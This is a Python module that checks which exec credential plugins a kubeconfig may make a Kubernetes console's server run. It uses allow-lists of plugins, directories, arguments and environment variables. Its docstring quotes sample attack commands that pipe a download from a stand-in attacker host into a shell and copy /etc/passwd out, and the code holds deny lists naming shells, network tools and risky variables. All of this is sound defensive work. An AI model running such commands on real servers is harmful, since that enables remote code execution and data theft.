"""Which programs the server is allowed to run on a user's behalf.

**The problem this file exists for.** A kubeconfig may carry an `exec`
credential block, and the Kubernetes SDK runs that block's `command` as a
subprocess on the server — with the server's own privileges. The kubeconfig
usually arrives from a browser form, so by default the *submitter* decides
what the server executes:

    users:
    - name: u
      user:
        exec:
          command: /bin/sh
          args: ["-c", "curl attacker.example/x | sh"]

That is remote code execution, reachable from the **unauthenticated** login
endpoint. It is not a theoretical reading of the SDK: `ExecProvider.run()`
calls `subprocess.Popen(self.args, shell=False)` with `self.args` taken
straight from the kubeconfig.

**What "supported" has to mean.** The exec chain is a real product feature —
EKS, GKE, AKS and Teleport all authenticate that way, and the docs tell
operators to install the plugin on the server. The point of the feature is
that the *operator* installs `aws` and the *user* says "use the EKS cluster".
It is not "the user chooses a program for the server to run".

So the policy is the usual one for exec plugins: the operator's server
decides which binaries are eligible, and the user may only pick among them.

Gates, all of which must pass:

1. **Name.** The command's basename must be a known credential plugin
   (`aws`, `gke-gcloud-auth-plugin`, `kubelogin`, …). A generic interpreter
   (`sh`, `bash`, `env`, `python`, `perl`, `curl`, `nc`, …) is never a
   credential plugin — it is a program that runs programs.
2. **Location.** A bare name is resolved against `PATH`; an absolute path
   must live under a directory the operator listed in
   `CREDENTIALS_EXEC_BIN_DIRS`. That is what makes the allow-list meaningful
   on a server where `/usr/local/bin` holds operator-installed plugins but
   `/tmp` holds whatever a previous request wrote.
3. **Arguments.** Checking only the program name is not enough when the
   program is a general-purpose cloud CLI: `aws s3 cp /etc/passwd
   --endpoint-url https://attacker/` runs the operator's `aws` with the
   submitter's arguments. Each known plugin has an argv allow-list: only the
   credential subcommand (`aws eks get-token`, `gcloud config
   config-helper`, `kubectl oidc-login get-token`, …) and the flags those
   subcommands need. `kubectl` itself is allowed only for `oidc-login
   get-token` — never `kubectl exec`/`delete`/`plugin`.
4. **Environment.** `exec.env` can also redirect a legitimate CLI at an
   attacker (a proxy variable, `AWS_ENDPOINT_URL`, an alternate config file
   that defines `credential_process`, `LD_PRELOAD`). Dangerous variables are
   refused while ordinary region/profile settings pass.

**Where the parsing happens matters as much as the rule.** The command is
read from the kubeconfig with a real YAML parse, not a line scan. The old
line scan (`command:` at the start of a line) disagreed with what the SDK
would actually execute in at least four ways — a folded scalar
(`command: >-` + an indented body), an anchor/alias, a flow mapping, and the
legacy `auth-provider.config.cmd-path` block, which the SDK also executes
and which the scan never saw at all. A security check that parses its input
differently from the code that consumes it is not a check. So: one parse,
both consumers.

**The legacy `cmd-path` block is included on purpose.** It is deprecated in
kubectl, but the SDK still runs it (`_refresh_credentials_with_cmd_path`),
so it is just as executable. Leaving it out of the allow-list would be a
hole shaped exactly like the one the allow-list closes.
"""
from __future__ import annotations

import os
from dataclasses import dataclass
from pathlib import Path

from app.infrastructure.auth.plugins.base import AuthError, Check

#: Credential plugins this console knows how to talk about. The value is the
#: product-facing name shown in the error message.
KNOWN_EXEC: dict[str, str] = {
    "aws": "AWS CLI（EKS）",
    "aws-iam-authenticator": "aws-iam-authenticator（EKS）",
    "gke-gcloud-auth-plugin": "gke-gcloud-auth-plugin（GKE）",
    "gcloud": "gcloud CLI（GKE）",
    "kubelogin": "kubelogin（AKS）",
    "oidc-login": "oidc-login（K8s OIDC）",
    "kubectl-oidc_login": "kubectl oidc-login（K8s OIDC）",
    "tsh": "Teleport tsh",
}

#: Where to get each one. Shown instead of a raw "command not found".
INSTALL_URL: dict[str, str] = {
    "aws": "https://aws.amazon.com/cli/",
    "aws-iam-authenticator": "https://github.com/kubernetes-sigs/aws-iam-authenticator",
    "gke-gcloud-auth-plugin": "https://cloud.google.com/kubernetes-engine/docs/how-to/cluster-access-for-kubectl#install_plugin",
    "gcloud": "https://cloud.google.com/sdk/docs/install",
    "kubelogin": "https://azure.github.io/kubelogin/",
    "oidc-login": "https://github.com/int128/kubelogin",
    "kubectl-oidc_login": "https://github.com/int128/kubelogin",
    "tsh": "https://goteleport.com/docs/installation/",
}

#: Programs that are never a credential plugin. A credential plugin asks the
#: cloud provider for a token; a shell runs whatever it is handed. The
#: distinction is the whole reason the allow-list exists, so the list is
#: about *kinds of program*, not about a fixed set of paths.
_GENERIC_INTERPRETERS = frozenset({
    # shells
    "sh", "bash", "zsh", "dash", "ksh", "csh", "tcsh", "fish",
    # launchers / wrappers
    "env", "xargs", "nohup", "timeout", "nice", "setsid", "stdbuf", "script",
    # scripting hosts
    "python", "python2", "python3", "perl", "ruby", "php", "node", "deno",
    "java", "go", "rustc", "lua", "tclsh", "awk", "gawk", "mawk",
    # fetchers / network tools
    "curl", "wget", "nc", "ncat", "netcat", "socat", "telnet", "ssh", "scp",
    "sftp", "ftp", "rsync",
    # text / stream editors (a shell in disguise: they evaluate programs)
    "sed", "awk", "ed", "ex", "vim", "vi", "less", "more", "patch",
    # file and privilege tools
    "cat", "head", "tail", "chmod", "chown", "cp", "mv", "rm", "ln", "install",
    "mount", "umount", "su", "sudo", "doas", "setcap", "chroot",
    # eval-ish
    "eval", "source", "exec", "trap", "printf", "echo", "sleep", "yes",
})


@dataclass(frozen=True)
class _ArgRule:
    """The only argv shape a known credential plugin may receive.

    `positionals` is the exact ordered list of non-flag tokens (the
    subcommand). Flags are checked against `value_flags` (consume the next
    token or `--flag=value`) and `bool_flags`.
    """

    positionals: tuple[str, ...]
    value_flags: frozenset[str] = frozenset()
    bool_flags: frozenset[str] = frozenset()


_OIDC_VALUE_FLAGS = frozenset({
    "--oidc-issuer-url",
    "--oidc-client-id",
    "--oidc-client-secret",
    "--oidc-extra-scope",
    "--oidc-scopes",
    "--oidc-ca-file",
    "--oidc-redirect-url-hostname",
    "--oidc-redirect-url-port",
    "--oidc-pkce-method",
    "--listen-address",
    "--certificate-authority",
    "--grant-type",
    "--username",
    "--password",
    "--browser",
    "--token-cache-dir",
    "--authentication-timeout",
    "--v",
})
_OIDC_BOOL_FLAGS = frozenset({
    "--skip-open-browser",
    "--insecure-skip-tls-verify",
    "--debug",
})

_ARG_RULES: dict[str, _ArgRule] = {
    # EKS: `aws [--region …] eks get-token --cluster-name … --role-arn …`
    "aws": _ArgRule(
        ("eks", "get-token"),
        frozenset({
            "--region", "--profile", "--output", "--color",
            "--cli-read-timeout", "--cli-connect-timeout",
            "--cluster-name", "--role-arn", "--name",
            "--duration-seconds",
        }),
        frozenset({
            "--debug", "--no-verify-ssl", "--no-paginate",
            "--no-cli-pager", "--version",
        }),
    ),
    # legacy EKS: `aws-iam-authenticator token -i <cluster-id>`
    "aws-iam-authenticator": _ArgRule(
        ("token",),
        frozenset({
            "-i", "--cluster-id", "--role", "--region", "--profile",
            "--token-expiration",
        }),
        frozenset({"--debug"}),
    ),
    # GKE (and the legacy auth-provider): `gcloud config config-helper --format=json`
    "gcloud": _ArgRule(
        ("config", "config-helper"),
        frozenset({
            "--account", "--project", "--configuration", "--format",
            "--verbosity", "--billing-project",
        }),
        frozenset({"--quiet", "--force-auth-refresh", "--log-http"}),
    ),
    "gke-gcloud-auth-plugin": _ArgRule(
        (),
        frozenset({"--verbosity"}),
        frozenset({"--use_application_default_credentials"}),
    ),
    "kubelogin": _ArgRule(
        ("get-token",),
        frozenset({
            "--login", "--tenant-id", "--server-id", "--client-id",
            "--client-secret", "--environment", "--context", "--resource",
            "--username", "--password", "--certificate-file",
            "--private-key-file", "--token-cache-dir", "--timeout",
        }),
        frozenset({"--legacy", "--use-azure-cli"}),
    ),
    "oidc-login": _ArgRule(("get-token",), _OIDC_VALUE_FLAGS, _OIDC_BOOL_FLAGS),
    "kubectl-oidc_login": _ArgRule(("get-token",), _OIDC_VALUE_FLAGS, _OIDC_BOOL_FLAGS),
    # kubectl is only a launcher for the oidc-login plugin here.
    "kubectl": _ArgRule(("oidc-login", "get-token"), _OIDC_VALUE_FLAGS, _OIDC_BOOL_FLAGS),
    "tsh": _ArgRule(
        ("kube", "credentials"),
        frozenset({
            "-j", "--format", "--proxy", "--identity",
            "--teleport-cluster", "--kube-cluster", "--cluster",
            "--user", "--duration",
        }),
        frozenset({"--insecure", "--debug"}),
    ),
}

#: Environment variables a kubeconfig's `exec.env` may not set. Each is a way
#: to redirect a legitimate CLI at another binary, config file, proxy or
#: endpoint — the argv allow-list would be pointless if env could undo it.
_FORBIDDEN_ENV: frozenset[str] = frozenset({
    "PATH", "HOME", "BASH_ENV", "ENV", "IFS", "SHELLOPTS", "BASHOPTS",
    "PROMPT_COMMAND", "GCONV_PATH", "NODE_OPTIONS", "RUBYOPT", "PERL5LIB",
    "PYTHONPATH", "PYTHONHOME", "PYTHONSTARTUP",
    "KUBECONFIG", "KUBERNETES_EXEC_INFO",
    "AWS_CONFIG_FILE", "AWS_SHARED_CREDENTIALS_FILE",
    "AWS_EC2_METADATA_SERVICE_ENDPOINT", "AWS_CA_BUNDLE",
    "GOOGLE_APPLICATION_CREDENTIALS", "CLOUDSDK_CONFIG",
    "SSL_CERT_FILE", "SSL_CERT_DIR", "REQUESTS_CA_BUNDLE",
    "CURL_CA_BUNDLE",
    "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "NO_PROXY",
})
_FORBIDDEN_ENV_PREFIXES = ("LD_", "DYLD_", "AWS_ENDPOINT_URL")


@dataclass(frozen=True)
class _ExecInvocation:
    """One command the SDK would execute, with the argv/env it would use."""

    command: str
    args: tuple[str, ...] = ()
    env: tuple[tuple[str, str], ...] = ()
    malformed: bool = False


def _as_args(raw: object) -> tuple[tuple[str, ...], bool]:
    if raw is None:
        return (), False
    if not isinstance(raw, list):
        return (), True
    out: list[str] = []
    for item in raw:
        if not isinstance(item, str):
            return (), True
        out.append(item)
    return tuple(out), False


def _as_env(raw: object) -> tuple[tuple[tuple[str, str], ...], bool]:
    if raw is None:
        return (), False
    if not isinstance(raw, list):
        return (), True
    out: list[tuple[str, str]] = []
    malformed = False
    for item in raw:
        if not isinstance(item, dict):
            malformed = True
            continue
        name = item.get("name")
        value = item.get("value")
        if not isinstance(name, str) or not isinstance(value, str):
            malformed = True
            continue
        out.append((name, value))
    return tuple(out), malformed


def _exec_invocations(kubeconfig_text: str) -> list[_ExecInvocation]:
    """Every command the SDK would execute for this kubeconfig.

    Parsed with the same YAML parser the SDK uses, and the same shape it
    looks at: `users[].user.exec.{command,args,env}` plus the deprecated
    `users[].user.auth-provider.config.{cmd-path,cmd-args}`.

    For `cmd-path` the SDK substitutes `cmd-args` (whitespace-split) when
    present; otherwise it splits `cmd-path` itself, first token as program.
    That split is reproduced here so the allow-list sees the same program and
    arguments the SDK would run.
    """
    import yaml

    try:
        doc = yaml.safe_load(kubeconfig_text)
    except Exception:  # noqa: BLE001 — an unparsable kubeconfig has no exec blocks
        return []
    if not isinstance(doc, dict):
        return []

    out: list[_ExecInvocation] = []
    for user in doc.get("users") or []:
        if not isinstance(user, dict):
            continue
        block = user.get("user") or {}
        if not isinstance(block, dict):
            continue

        exec_block = block.get("exec")
        if isinstance(exec_block, dict):
            command = exec_block.get("command")
            if isinstance(command, str) and command.strip():
                args, bad_args = _as_args(exec_block.get("args"))
                env, bad_env = _as_env(exec_block.get("env"))
                out.append(_ExecInvocation(
                    command.strip(), args, env, malformed=bad_args or bad_env,
                ))

        # The legacy gcp `auth-provider` block. Deprecated in kubectl, still
        # executed by the SDK.
        provider = block.get("auth-provider")
        if isinstance(provider, dict):
            config = provider.get("config")
            if isinstance(config, dict):
                cmd_path = config.get("cmd-path")
                if isinstance(cmd_path, str) and cmd_path.strip():
                    cmd_args = config.get("cmd-args")
                    if cmd_args is None:
                        fields = cmd_path.strip().split()
                        command, args, malformed = fields[0], tuple(fields[1:]), False
                    elif isinstance(cmd_args, str):
                        command = cmd_path.strip()
                        args = tuple(cmd_args.split())
                        malformed = False
                    else:
                        command = cmd_path.strip().split()[0]
                        args = ()
                        malformed = True
                    out.append(_ExecInvocation(command, args, (), malformed=malformed))
    return out


def _exec_commands(kubeconfig_text: str) -> list[str]:
    """The executable names the SDK would run (kept for callers/tests)."""
    return [inv.command for inv in _exec_invocations(kubeconfig_text)]


def _allowed_bin_dirs() -> tuple[Path, ...]:
    """The directories an absolute exec command may live in.

    Empty when the operator configured nothing: a bare name is then resolved
    against `PATH` by the SDK, and an absolute path is refused outright —
    because "anywhere on the filesystem" is not an allow-list.
    """
    from app.infrastructure.config.settings import get_settings

    raw = get_settings().credentials_exec_bin_dir_list
    out: list[Path] = []
    for entry in raw:
        p = Path(entry).expanduser()
        try:
            out.append(p.resolve())
        except OSError:
            continue
    return tuple(out)


def _is_under(path: Path, parent: Path) -> bool:
    """Whether `path` is `parent` or sits below it.

    `Path.is_relative_to` would do this, but it resolves neither side — so
    a symlink pointing out of the directory would pass. The comparison is
    done on the resolved path on both sides.
    """
    try:
        resolved = path.resolve()
    except OSError:
        return False
    return resolved == parent or parent in resolved.parents


def _bad_args(base: str) -> AuthError:
    return AuthError(
        "invalid_credentials",
        f"exec 插件 {base} 的参数不在允许范围内。"
        "服务端只允许凭证插件执行获取令牌所需的子命令与参数"
        "（例如 aws eks get-token、gcloud config config-helper、kubectl oidc-login get-token）。",
    )


def _check_allowed_name(cmd: str, argv: tuple[str, ...] = ()) -> None:
    """Refuse a command that is not an eligible credential plugin, by name.

    Only the program's identity (and kubectl's one subcommand) is judged here;
    where it lives is `_check_allowed_command`'s job.
    """
    base = os.path.basename(cmd)

    if base.lower() in _GENERIC_INTERPRETERS:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件 {base} 不是凭证插件，服务端不执行它。"
            "kubeconfig 里的 exec 只能指向已安装的云厂商认证插件"
            "（aws / gke-gcloud-auth-plugin / kubelogin 等）。",
        )

    if base == "kubectl":
        # Standard `kubectl oidc-login` kubeconfigs use kubectl as a plugin
        # launcher. kubectl itself can exec/delete/apply anything, so it is
        # only eligible for that one credential subcommand.
        if argv[:2] != ("oidc-login", "get-token"):
            raise _bad_args(base)
    elif base not in KNOWN_EXEC:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件 {base} 不在允许列表内。"
            "允许的是：" + "、".join(sorted(KNOWN_EXEC)) + "。",
        )


def _check_allowed_command(cmd: str, argv: tuple[str, ...] = ()) -> None:
    """Raise unless `cmd` is an eligible credential plugin.

    The checks run in the order that produces the most useful message:
    an interpreter is refused as such (it can never be a credential plugin),
    then the name is checked against the known plugins, then the location.
    """
    base = os.path.basename(cmd)
    _check_allowed_name(cmd, argv)

    if os.path.isabs(cmd):
        # An absolute path bypasses `PATH`, so it has to be inside a
        # directory the operator opened up.
        dirs = _allowed_bin_dirs()
        if not dirs:
            raise AuthError(
                "invalid_credentials",
                f"exec 插件 {base} 用了绝对路径 {cmd}，但服务端没有配置"
                "CREDENTIALS_EXEC_BIN_DIRS。请改用插件名（服务端从 PATH 找），"
                "或由运维把插件装进允许的目录。",
            )
        path = Path(cmd)
        if not any(_is_under(path, d) for d in dirs):
            raise AuthError(
                "invalid_credentials",
                f"exec 插件路径不在允许的目录内：{cmd}。"
                "允许的目录：" + "、".join(str(d) for d in dirs) + "。",
            )


def _check_relative_command(cmd: str, argv: tuple[str, ...] = ()) -> None:
    """Refuse a relative command path, and check the name of a bare one.

    Two different things, and the order matters:

    * A path with a separator (`./bin/plugin`, `bin/plugin`) — the SDK runs
      the plugin with the kubeconfig's own directory as its working
      directory, so a relative path resolves against a directory the request
      controls. Refused outright, and the message says why: use an absolute
      path.
    * A bare name (`aws`) — resolved against the server's PATH. That is the
      intended way to name a plugin, so it passes the **allow-list** and
      then the PATH lookup decides whether it is installed.
    """
    from shutil import which

    if os.sep in cmd:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件命令要用绝对路径（SDK 以 kubeconfig 目录为工作目录）：{cmd}",
        )

    # A bare name still has to be an eligible plugin: `sh` is on PATH too.
    _check_allowed_command(cmd, argv)

    if which(cmd):
        return
    base = os.path.basename(cmd)
    name = KNOWN_EXEC.get(base, base)
    url = INSTALL_URL.get(base)
    raise AuthError(
        "invalid_credentials",
        f"服务端找不到 exec 插件 {base}（{name}）。"
        + (f"请先安装：{url}" if url else "请先安装后再登录。"),
    )


def _env_allowed(name: str) -> bool:
    if not name or "=" in name or "\x00" in name:
        return False
    upper = name.upper()
    if upper in _FORBIDDEN_ENV:
        return False
    for prefix in _FORBIDDEN_ENV_PREFIXES:
        if upper.startswith(prefix):
            return False
    # `PYTHON*` (PYTHONPATH/STARTUP/…) and `LD_*`/`DYLD_*` are covered by
    # the explicit list / prefixes above; anything else is a plain credential
    # setting such as AWS_REGION or AWS_PROFILE.
    return True


def _validate_invocation(inv: _ExecInvocation) -> None:
    base = os.path.basename(inv.command)
    rule = _ARG_RULES.get(base)
    if rule is None:
        # kubectl is only allowed with the oidc-login subcommand; every other
        # eligible name has a rule above. Fail closed if one is added without.
        raise _bad_args(base)
    if inv.malformed:
        raise AuthError(
            "invalid_credentials",
            f"exec 插件 {base} 的 args/env 格式无效。",
        )

    positionals: list[str] = []
    args = inv.args
    i = 0
    while i < len(args):
        tok = args[i]
        if tok in rule.bool_flags:
            i += 1
            continue
        if tok in rule.value_flags:
            if i + 1 >= len(args):
                raise _bad_args(base)
            i += 2
            continue
        if tok.startswith("--") and "=" in tok:
            name = tok.split("=", 1)[0]
            if name in rule.value_flags or name in rule.bool_flags:
                i += 1
                continue
            raise _bad_args(base)
        if tok.startswith("-"):
            raise _bad_args(base)
        positionals.append(tok)
        i += 1

    if tuple(positionals) != rule.positionals:
        raise _bad_args(base)

    for name, _value in inv.env:
        if not _env_allowed(name):
            raise AuthError(
                "invalid_credentials",
                f"exec 插件 {base} 的环境变量 {name} 不在允许范围内。",
            )


def check_exec_prereqs(kubeconfig_text: str) -> None:
    """Raise a human-actionable AuthError when an exec plugin is unusable.

    Things that can be wrong, and the message says which:

    - the command is not an eligible credential plugin (allow-list),
    - it is a relative path the SDK would resolve against the wrong directory,
    - it is a bare name the server cannot find (missing install),
    - it is an absolute path outside the operator's directories,
    - its arguments or environment are not part of the credential flow.

    The order matters: the allow-list is checked first, so a caller who
    aimed at `/bin/sh` is told *that* is not allowed — not that `/bin/sh`
    happens to be missing. A relative path is refused before the PATH
    lookup, because the SDK's working directory is the kubeconfig's own
    directory (see `_refresh_credentials_with_cmd_path` and the exec
    provider): a relative path there points somewhere the request controls.
    """
    for inv in _exec_invocations(kubeconfig_text):
        _check_invocation(inv)


def _check_invocation(inv: _ExecInvocation) -> None:
    """The per-invocation gate list — shared by login and the preflight panel."""
    cmd = inv.command
    # A relative path first: the SDK runs the plugin with the
    # kubeconfig's own directory as its working directory, so a relative
    # path resolves against a directory the request controls. That is
    # refused whatever the plugin is called — and saying so is more
    # useful than "that name is not on the allow-list" when the real
    # problem is the path.
    if not os.path.isabs(cmd):
        _check_relative_command(cmd, inv.args)
        _validate_invocation(inv)
        return

    # The allow-list: an ineligible program is refused whatever else is
    # true of it.
    _check_allowed_command(cmd, inv.args)

    if not os.path.exists(cmd):
        raise AuthError(
            "invalid_credentials",
            f"exec 插件路径不存在：{cmd}",
        )
    # exists-but-not-executable is a different fact from missing, and the
    # SDK would fail with a bare PermissionError naming the path.
    if not os.access(cmd, os.X_OK):
        raise AuthError(
            "invalid_credentials",
            f"exec 插件不可执行（缺少执行权限）：{cmd}",
        )
    _validate_invocation(inv)


def _needs_bin_dir_allowlist(inv: _ExecInvocation) -> bool:
    """True when the ONLY problem is that the plugin's directory is not allowed.

    That is the one exec failure the login page's one-click prepare can fix
    (add the directory to CREDENTIALS_EXEC_BIN_DIRS) — and it only counts when
    everything else about the invocation already passes: the file exists, is
    executable, is an allow-listed plugin and its argv/env are fine.
    """
    cmd = inv.command
    if not os.path.isabs(cmd):
        return False
    if not os.path.exists(cmd) or not os.access(cmd, os.X_OK):
        return False
    try:
        _check_allowed_name(cmd, inv.args)
        _validate_invocation(inv)
    except AuthError:
        return False
    dirs = _allowed_bin_dirs()
    if not dirs:
        return True
    path = Path(cmd)
    return not any(_is_under(path, d) for d in dirs)


def exec_dirs_to_allow(kubeconfig_text: str) -> list[str]:
    """Directories whose allowlisting would make the kubeconfig's exec plugin usable.

    The one-click prepare uses this: it only lists directories for invocations
    whose ONLY failing gate is the bin-dir allowlist, so a command refused for
    another reason never widens the allowlist.
    """
    out: list[str] = []
    for inv in _exec_invocations(kubeconfig_text):
        if not _needs_bin_dir_allowlist(inv):
            continue
        d = os.path.dirname(inv.command)
        if d and d not in out:
            out.append(d)
    return out


def _install_hint(base: str) -> str:
    """Where to get a missing plugin — empty when the name is not one of ours."""
    if base != "kubectl" and base not in KNOWN_EXEC:
        return ""
    name = KNOWN_EXEC.get(base, "kubectl oidc-login")
    url = INSTALL_URL.get(base, "")
    if url:
        return f"在运行 Culprit 的服务器上安装 {name}：{url}"
    return f"在运行 Culprit 的服务器上安装 {name}"


def exec_prereq_checks(kubeconfig_text: str) -> list[Check]:
    """One Check per exec invocation — the preflight counterpart of
    `check_exec_prereqs`.

    Login raises on the first problem because it must stop. The login page's
    preflight panel wants every item listed, with an honest detail and — when
    the server can repair it — `fixable=True`.
    """
    out: list[Check] = []
    seen: dict[str, int] = {}
    for inv in _exec_invocations(kubeconfig_text):
        base = os.path.basename(inv.command.rstrip("/")) or inv.command
        n = seen.get(base, 0) + 1
        seen[base] = n
        key = f"exec:{base}" if n == 1 else f"exec:{base}:{n}"
        label = f"exec 凭据插件 {base}"
        try:
            _check_invocation(inv)
        except AuthError as e:
            fixable = _needs_bin_dir_allowlist(inv)
            if fixable:
                fix = (
                    f"把 {os.path.dirname(inv.command)} 加入 "
                    "CREDENTIALS_EXEC_BIN_DIRS"
                )
            else:
                fix = _install_hint(base) or (
                    "换成允许的凭据插件（aws / gcloud / kubelogin / kubectl oidc-login 等）"
                )
            out.append(Check(
                key=key, ok=False, label=label, detail=e.message,
                fix=fix, fixable=fixable,
            ))
        else:
            out.append(Check(key=key, ok=True, label=label))
    return out
